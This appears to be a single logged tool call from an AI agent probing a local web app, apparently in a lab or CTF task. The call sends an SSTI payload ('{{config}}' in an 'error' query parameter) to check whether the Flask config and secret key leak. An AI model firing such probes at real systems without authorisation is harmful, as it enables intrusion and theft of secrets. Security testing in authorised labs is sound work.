# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response contains 'SECRET' or config dict content then SSTI via render_template_string; if literal {{config}} then SSTI confirmed absent on this vector","directly_call_identifier":"ssti_config_error_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"SECRET","method":"GET","query-params":"error={{config}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32771/"}}
```

